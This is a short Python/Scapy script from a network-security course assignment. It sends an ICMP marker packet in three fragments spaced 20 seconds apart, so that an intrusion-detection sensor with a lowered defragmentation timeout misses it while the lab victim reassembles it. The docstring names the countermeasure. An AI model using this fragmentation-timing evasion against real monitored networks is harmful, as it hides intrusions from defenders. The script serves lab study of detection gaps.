#!/usr/bin/env python3
"""Technique 4 - low-and-slow timing + fragmentation (MACSH6011 Assignment 2).

Splits the NETSEC-T4 marker across three fragments delivered 20 s apart -
slower than a (deliberately lowered) sensor defrag timeout of 5 s, but within
the Windows victim's ~60 s reassembly window. The sensor times out and discards
its partial reassembly (reassembled: 0, no alert) while the victim reassembles
the complete datagram and replies. The countermeasure raises the sensor's
defrag.timeout above the victim's window.

Authorised lab use only - target is the controlled testbed victim 10.0.0.100.
"""
from scapy.all import *
import random, time

dst = "10.0.0.100"
pid = random.randint(1, 65535)
gap = 20  # > sensor timeout (5 s); 2 gaps = 40 s total, < victim ~60 s window
pkt = IP(dst=dst, id=pid, proto=1)/ICMP(type=8, id=0x4444, seq=1)/Raw(b"NETSEC-T4" + b"X"*7)  # 24 B -> 3 fragments
frags = fragment(pkt, fragsize=8)
print(f"sending {len(frags)} fragments {gap}s apart, id={pid}")
for i, f in enumerate(frags):
    send(f, verbose=0)
    print(f"  frag {i} offset={f[IP].frag*8}B sent")
    if i != len(frags) - 1:
        time.sleep(gap)
print("done")
